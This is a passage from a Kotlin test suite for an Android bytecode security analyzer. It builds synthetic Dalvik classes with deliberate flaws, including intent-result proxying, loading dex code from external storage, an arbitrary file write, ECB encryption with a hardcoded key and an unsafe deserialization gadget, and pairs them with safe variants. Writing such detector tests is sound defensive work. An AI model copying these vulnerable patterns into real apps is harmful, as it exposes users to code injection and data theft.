                    receiverClass = "Lcom/suite/b/ReloadRecv;",
                    actions = listOf("com.suite.b.ACTION_RELOAD"),
                    isExported = true,
                    registeringClass = "Lcom/suite/b/HostActivity;"
                )
            )
        )

        val sumA = CrossAppSummary.fromAnalysis(manifestA, "AppA", dexA)
        val sumB = CrossAppSummary.fromAnalysis(manifestB, "AppB", dexB)
        assertThat(sumB.exportedCustomActions).contains("com.suite.b.ACTION_RELOAD")

        val sec = SecurityAnalyzer()
        val resA = sec.analyzeCrossApp(manifestA, dexA, listOf(sumB))
        val resB = sec.analyzeCrossApp(manifestB, dexB, listOf(sumA))

        // Symmetric: AppA sees both outbound edges; AppB sees both inbound edges (dynamic receiver + sharedUserId internal service)
        assertThat(resA.ipcLinks.map { "${it.direction}:${it.summary}" }).containsExactly(
            "OUTBOUND_INTENT:Sender → AppB (com.suite.b.ACTION_RELOAD)",
            "OUTBOUND_INTENT:Sender → AppB (InternalService)"
        )
        assertThat(resB.ipcLinks.map { "${it.direction}:${it.summary}" }).containsExactly(
            "INBOUND_INTENT:AppA → HostActivity (dynamic receiver)",
            "INBOUND_INTENT:AppA → InternalService"
        )
        assertThat(resB.ipcLinks.first { it.summary.endsWith("InternalService") }.detail).contains("[sharedUserId]")

        // Without matching sharedUserId, non-exported InternalService must NOT produce an inbound link on AppB
        val resBNoUid = sec.analyzeCrossApp(manifestB.copy(sharedUserId = null), dexB, listOf(sumA))
        assertThat(resBNoUid.ipcLinks.map { it.summary }).doesNotContain("AppA → InternalService")
    }

    // ==================== Deep Bytecode Security Analysis Unit Tests ====================

    private fun runDeepAnalyzer(
        classes: Map<String, DexBackedClassDef>,
        staticUriFields: Map<String, String> = emptyMap(),
        passwordViewIds: Set<Int> = emptySet(),
        receiverActionsByClass: Map<String, Set<String>> = emptyMap(),
        manifestComponentsByAction: Map<String, Set<String>> = emptyMap()
    ): List<SecurityPatternDetector.DetectedPattern> {
        val hierarchy = classes.values.mapNotNull { c -> c.superclass?.let { c.type to it } }.toMap()
        val engine = InterproceduralTaintEngine(
            classHierarchy = hierarchy,
            classIndex = classes,
            staticUriFields = staticUriFields.toMutableMap(),
            passwordViewIds = passwordViewIds
        )
        for (cls in classes.values) {
            engine.preScanPasswordViews(cls)
        }
        val analyzer = DeepBytecodeSecurityAnalyzer(engine, receiverActionsByClass, manifestComponentsByAction)
        for (cls in classes.values) {
            analyzer.process(cls, emptyMap())
        }
        return analyzer.finalizeAndGetResults()
    }

    @Test
    fun `DeepBytecodeSecurityAnalyzer detects INTENT_RESULT_PROXY across direct field and implicit onActivityResult`() {
        val getIntent = ImmutableMethodReference("Landroid/app/Activity;", "getIntent", emptyList(), "Landroid/content/Intent;")
        val setResult = ImmutableMethodReference("Landroid/app/Activity;", "setResult", listOf("I", "Landroid/content/Intent;"), "V")
        val intentInitAct = ImmutableMethodReference("Landroid/content/Intent;", "<init>", listOf("Ljava/lang/String;"), "V")
        val intentInitExplicit = ImmutableMethodReference("Landroid/content/Intent;", "<init>", listOf("Landroid/content/Context;", "Ljava/lang/Class;"), "V")
        val startForResult = ImmutableMethodReference("Landroid/app/Activity;", "startActivityForResult", listOf("Landroid/content/Intent;", "I"), "V")
        val fieldI = ImmutableFieldReference("Lcom/test/FieldEchoAct;", "i", "Landroid/content/Intent;")

        // 1. Direct getIntent() -> setResult(-1, intent)
        val directEcho = ImmutableClassDef(
            "Lcom/test/DirectEchoAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/DirectEchoAct;", "onCreate", listOf(ImmutableMethodParameter("Landroid/os/Bundle;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, getIntent),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction11n(Opcode.CONST_4, 1, -1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 2, 1, 0, 0, 0, setResult),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        // 2. Field echo: Activity stores getIntent() in field `i`; separate Listener calls act.setResult(0, act.i)
        val fieldEchoAct = ImmutableClassDef(
            "Lcom/test/FieldEchoAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null,
            listOf(ImmutableField("Lcom/test/FieldEchoAct;", "i", "Landroid/content/Intent;", AccessFlags.PUBLIC.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "Lcom/test/FieldEchoAct;", "onCreate", listOf(ImmutableMethodParameter("Landroid/os/Bundle;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, getIntent),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction22c(Opcode.IPUT_OBJECT, 0, 1, fieldI),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )
        val fieldEchoListener = ImmutableClassDef(
            "Lcom/test/FieldEchoListener;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/FieldEchoListener;", "onClick", listOf(ImmutableMethodParameter("Lcom/test/FieldEchoAct;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 3, fieldI),
                            ImmutableInstruction11n(Opcode.CONST_4, 1, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 3, 1, 0, 0, 0, setResult),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        // 3. Implicit startActivityForResult -> onActivityResult echoes data into setResult
        val implicitProxyAct = ImmutableClassDef(
            "Lcom/test/ImplicitProxyAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/ImplicitProxyAct;", "launch", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/content/Intent;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("com.test.GRANT")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, intentInitAct),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 3, 0, 2, 0, 0, startForResult),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/ImplicitProxyAct;", "onActivityResult",
                    listOf(
                        ImmutableMethodParameter("I", null, null),
                        ImmutableMethodParameter("I", null, null),
                        ImmutableMethodParameter("Landroid/content/Intent;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction11n(Opcode.CONST_4, 0, -1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 1, 0, 4, 0, 0, setResult),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        // 4. Safe explicit startActivityForResult -> onActivityResult echoes internal result (must NOT fire)
        val explicitSafeAct = ImmutableClassDef(
            "Lcom/test/ExplicitSafeAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/ExplicitSafeAct;", "launch", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/content/Intent;")),
                            ImmutableInstruction21c(Opcode.CONST_CLASS, 1, ImmutableTypeReference("Lcom/test/InternalAct;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 0, 3, 1, 0, 0, intentInitExplicit),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 3, 0, 2, 0, 0, startForResult),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/ExplicitSafeAct;", "onActivityResult",
                    listOf(
                        ImmutableMethodParameter("I", null, null),
                        ImmutableMethodParameter("I", null, null),
                        ImmutableMethodParameter("Landroid/content/Intent;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction11n(Opcode.CONST_4, 0, -1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 1, 0, 4, 0, 0, setResult),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val classes = buildDexClasses(directEcho, fieldEchoAct, fieldEchoListener, implicitProxyAct, explicitSafeAct)
        val hits = runDeepAnalyzer(classes).filter { it.category == "INTENT_RESULT_PROXY" }
        assertThat(hits.map { it.sourceClass }).containsExactly(
            "Lcom/test/DirectEchoAct;",
            "Lcom/test/FieldEchoAct;",
            "Lcom/test/ImplicitProxyAct;"
        )
    }

    @Test
    fun `DeepBytecodeSecurityAnalyzer detects untrusted package and external dex loads while respecting signature checks`() {
        val createPkgCtx = ImmutableMethodReference(
            "Landroid/content/Context;", "createPackageContext", listOf("Ljava/lang/String;", "I"), "Landroid/content/Context;"
        )
        val checkSigs = ImmutableMethodReference(
            "Landroid/content/pm/PackageManager;", "checkSignatures", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "I"
        )
        val fileInit = ImmutableMethodReference("Ljava/io/File;", "<init>", listOf("Ljava/lang/String;"), "V")
        val fileAbs = ImmutableMethodReference("Ljava/io/File;", "getAbsolutePath", emptyList(), "Ljava/lang/String;")
        val dclInit = ImmutableMethodReference(
            "Ldalvik/system/DexClassLoader;", "<init>",
            listOf("Ljava/lang/String;", "Ljava/lang/String;", "Ljava/lang/String;", "Ljava/lang/ClassLoader;"), "V"
        )

        val badLoader = ImmutableClassDef(
            "Lcom/test/BadPluginLoader;", AccessFlags.PUBLIC.value, "Landroid/app/Application;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/BadPluginLoader;", "loadPlugin", listOf(ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction11n(Opcode.CONST_4, 0, 3),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 2, 3, 0, 0, 0, createPkgCtx),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/BadPluginLoader;", "loadSdcardDex", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        6,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/io/File;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("/sdcard/updater.apk")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, fileInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, fileAbs),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ldalvik/system/DexClassLoader;")),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 5, 0, 1, 2, 2, 2, dclInit),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val verifiedLoader = ImmutableClassDef(
            "Lcom/test/VerifiedPluginLoader;", AccessFlags.PUBLIC.value, "Landroid/app/Application;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/VerifiedPluginLoader;", "loadVerified",
                    listOf(
                        ImmutableMethodParameter("Landroid/content/pm/PackageManager;", null, null),
                        ImmutableMethodParameter("Ljava/lang/String;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 3, 4, 4, 0, 0, checkSigs),
                            ImmutableInstruction11n(Opcode.CONST_4, 0, 3),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 2, 4, 0, 0, 0, createPkgCtx),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val classes = buildDexClasses(badLoader, verifiedLoader)
        val hits = runDeepAnalyzer(classes)
        assertThat(hits.map { "${it.category}:${it.sourceClass}" }).containsExactly(
            "UNTRUSTED_PACKAGE_CODE_LOAD:Lcom/test/BadPluginLoader;",
            "EXTERNAL_DEX_LOAD:Lcom/test/BadPluginLoader;"
        )
    }

    @Test
    fun `DeepBytecodeSecurityAnalyzer detects inter-procedural ARBITRARY_FILE_WRITE and skips read-only ParcelFileDescriptor`() {
        val getStringExtra = ImmutableMethodReference(
            "Landroid/content/Intent;", "getStringExtra", listOf("Ljava/lang/String;"), "Ljava/lang/String;"
        )
        val fileInit = ImmutableMethodReference("Ljava/io/File;", "<init>", listOf("Ljava/lang/String;"), "V")
        val fwInit = ImmutableMethodReference("Ljava/io/FileWriter;", "<init>", listOf("Ljava/io/File;"), "V")
        val pfdOpen = ImmutableMethodReference(
            "Landroid/os/ParcelFileDescriptor;", "open", listOf("Ljava/io/File;", "I"), "Landroid/os/ParcelFileDescriptor;"
        )
        val getDumpFileRef = ImmutableMethodReference(
            "Lcom/test/LoggerSvc;", "getDumpFile", listOf("Landroid/content/Intent;"), "Ljava/io/File;"
        )
        val dumpLogsRef = ImmutableMethodReference(
            "Lcom/test/LoggerSvc;", "dumpLogs", listOf("Ljava/io/File;"), "V"
        )

        val vulnSvc = ImmutableClassDef(
            "Lcom/test/LoggerSvc;", AccessFlags.PUBLIC.value, "Landroid/app/IntentService;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/LoggerSvc;", "getDumpFile", listOf(ImmutableMethodParameter("Landroid/content/Intent;", null, null)),
                    "Ljava/io/File;", AccessFlags.PRIVATE.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("file")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 3, 0, 0, 0, 0, getStringExtra),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/io/File;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 0, 0, 0, 0, fileInit),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 1)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/LoggerSvc;", "dumpLogs", listOf(ImmutableMethodParameter("Ljava/io/File;", null, null)),
                    "V", AccessFlags.PRIVATE.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/io/FileWriter;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 2, 0, 0, 0, fwInit),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/LoggerSvc;", "onHandleIntent", listOf(ImmutableMethodParameter("Landroid/content/Intent;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 2, 0, 0, 0, getDumpFileRef),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 0, 0, 0, 0, dumpLogsRef),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        // Safe read-only ParcelFileDescriptor.open(file, MODE_READ_ONLY = 0x10000000) must NOT fire ARBITRARY_FILE_WRITE
        val safeReader = ImmutableClassDef(
            "Lcom/test/SafeReader;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/SafeReader;", "openReadOnly", listOf(ImmutableMethodParameter("Landroid/content/Intent;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("path")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 4, 0, 0, 0, 0, getStringExtra),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/io/File;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 0, 0, 0, 0, fileInit),
                            ImmutableInstruction31i(Opcode.CONST, 2, 0x10000000), // MODE_READ_ONLY
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 1, 2, 0, 0, 0, pfdOpen),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val classes = buildDexClasses(vulnSvc, safeReader)
        val hits = runDeepAnalyzer(classes).filter { it.category == "ARBITRARY_FILE_WRITE" }
        assertThat(hits.map { it.sourceClass }).containsExactly("Lcom/test/LoggerSvc;")
    }

    @Test
    fun `DeepBytecodeSecurityAnalyzer detects UNTRUSTED_URI_EXTERNAL_COPY only with implicit startActivityForResult`() {
        val intentInitAct = ImmutableMethodReference("Landroid/content/Intent;", "<init>", listOf("Ljava/lang/String;"), "V")
        val startForResult = ImmutableMethodReference("Lcom/test/PickerAct;", "startActivityForResult", listOf("Landroid/content/Intent;", "I"), "V")
        val getData = ImmutableMethodReference("Landroid/content/Intent;", "getData", emptyList(), "Landroid/net/Uri;")
        val getExtCache = ImmutableMethodReference("Landroid/content/Context;", "getExternalCacheDir", emptyList(), "Ljava/io/File;")
        val getCr = ImmutableMethodReference("Landroid/content/Context;", "getContentResolver", emptyList(), "Landroid/content/ContentResolver;")
        val openIn = ImmutableMethodReference("Landroid/content/ContentResolver;", "openInputStream", listOf("Landroid/net/Uri;"), "Ljava/io/InputStream;")
        val fosInit = ImmutableMethodReference("Ljava/io/FileOutputStream;", "<init>", listOf("Ljava/io/File;"), "V")
        val copyHelperRef = ImmutableMethodReference("Lcom/test/CopyUtil;", "copyToCache", listOf("Landroid/content/Context;", "Landroid/net/Uri;"), "Ljava/io/File;")

        val copyUtil = ImmutableClassDef(
            "Lcom/test/CopyUtil;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/CopyUtil;", "copyToCache",
                    listOf(
                        ImmutableMethodParameter("Landroid/content/Context;", null, null),
                        ImmutableMethodParameter("Landroid/net/Uri;", null, null)
                    ),
                    "Ljava/io/File;", AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, getExtCache),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, getCr),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 4, 0, 0, 0, openIn),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Ljava/io/FileOutputStream;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 2, 0, 0, 0, 0, fosInit),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0)
                        ),
                        null, null
                    )
                )
            )
        )

        val pickerAct = ImmutableClassDef(
            "Lcom/test/PickerAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/PickerAct;", "onActivityResult",
                    listOf(
                        ImmutableMethodParameter("I", null, null),
                        ImmutableMethodParameter("I", null, null),
                        ImmutableMethodParameter("Landroid/content/Intent;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, getData),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 1, 0, 0, 0, 0, copyHelperRef),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )
        // Inner class invokes implicit ACTION_PICK startActivityForResult on PickerAct
        val pickerListener = ImmutableClassDef(
            "Lcom/test/PickerAct\$1;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/PickerAct\$1;", "onClick", listOf(ImmutableMethodParameter("Lcom/test/PickerAct;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/content/Intent;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("android.intent.action.PICK")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, intentInitAct),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 4, 0, 2, 0, 0, startForResult),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val classesWithPick = buildDexClasses(copyUtil, pickerAct, pickerListener)
        assertThat(runDeepAnalyzer(classesWithPick).map { it.category }).containsExactly("UNTRUSTED_URI_EXTERNAL_COPY")

        // Without implicit startActivityForResult, must NOT fire
        val classesNoPick = buildDexClasses(copyUtil, pickerAct)
        assertThat(runDeepAnalyzer(classesNoPick).filter { it.category == "UNTRUSTED_URI_EXTERNAL_COPY" }).isEmpty()
    }

    @Test
    fun `DeepBytecodeSecurityAnalyzer detects symmetric ECB and hardcoded SecretKeySpec while ignoring RSA ECB padding`() {
        val getCipher = ImmutableMethodReference("Ljavax/crypto/Cipher;", "getInstance", listOf("Ljava/lang/String;"), "Ljavax/crypto/Cipher;")
        val getBytes = ImmutableMethodReference("Ljava/lang/String;", "getBytes", emptyList(), "[B")
        val sksInit = ImmutableMethodReference("Ljavax/crypto/spec/SecretKeySpec;", "<init>", listOf("[B", "Ljava/lang/String;"), "V")

        val cryptoClass = ImmutableClassDef(
            "Lcom/test/CryptoTest;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/CryptoTest;", "weakAes", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("AES")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, getCipher),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("49u5gh249gh24985ghf429gh4ch8f23f")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, getBytes),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Ljavax/crypto/spec/SecretKeySpec;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 2, 1, 0, 0, 0, sksInit),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/CryptoTest;", "safeRsaAndGcm", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("RSA/ECB/PKCS1Padding")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, getCipher),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("AES/GCM/NoPadding")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 1, 0, 0, 0, 0, getCipher),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val hits = runDeepAnalyzer(buildDexClasses(cryptoClass))
        assertThat(hits.map { "${it.category}:${it.sourceMethod}" }).containsExactly(
            "WEAK_CRYPTO_ECB:weakAes",
            "HARDCODED_CRYPTO_KEY:weakAes"
        )
    }

    @Test
    fun `DeepBytecodeSecurityAnalyzer detects unsafe deserialization gadgets while ignoring Parcel Class getClassLoader`() {
        val readString = ImmutableMethodReference("Landroid/os/Parcel;", "readString", emptyList(), "Ljava/lang/String;")
        val forName = ImmutableMethodReference("Ljava/lang/Class;", "forName", listOf("Ljava/lang/String;"), "Ljava/lang/Class;")
        val fromJson = ImmutableMethodReference("Lcom/google/gson/Gson;", "fromJson", listOf("Ljava/lang/String;", "Ljava/lang/Class;"), "Ljava/lang/Object;")
        val getCl = ImmutableMethodReference("Ljava/lang/Class;", "getClassLoader", emptyList(), "Ljava/lang/ClassLoader;")
        val readUtf = ImmutableMethodReference("Ljava/io/ObjectInputStream;", "readUTF", emptyList(), "Ljava/lang/String;")
        val fileInit = ImmutableMethodReference("Ljava/io/File;", "<init>", listOf("Ljava/lang/String;"), "V")
        val fileDelete = ImmutableMethodReference("Ljava/io/File;", "delete", emptyList(), "Z")
        val ptrField = ImmutableFieldReference("Lcom/test/NativeGadget;", "ptr", "J")
        val freePtr = ImmutableMethodReference("Lcom/test/NativeGadget;", "freePtr", listOf("J"), "V")

        // 1. Parcel.readString -> Class.forName -> Gson.fromJson (VULNERABLE)
        val parcelGson = ImmutableClassDef(
            "Lcom/test/ParcelGson;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/ParcelGson;", "<init>",
                    listOf(
                        ImmutableMethodParameter("Landroid/os/Parcel;", null, null),
                        ImmutableMethodParameter("Lcom/google/gson/Gson;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, readString),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, forName),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 4, 0, 1, 0, 0, fromJson),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        // 2. Parcel.readString -> Class.forName -> Class.getClassLoader only (SAFE View SavedState idiom)
        val parcelSafeCl = ImmutableClassDef(
            "Lcom/test/ParcelSafeCl;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/ParcelSafeCl;", "<init>", listOf(ImmutableMethodParameter("Landroid/os/Parcel;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, readString),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, forName),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, getCl),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        // 3. Serializable.readObject -> File.delete
        val deleteSer = ImmutableClassDef(
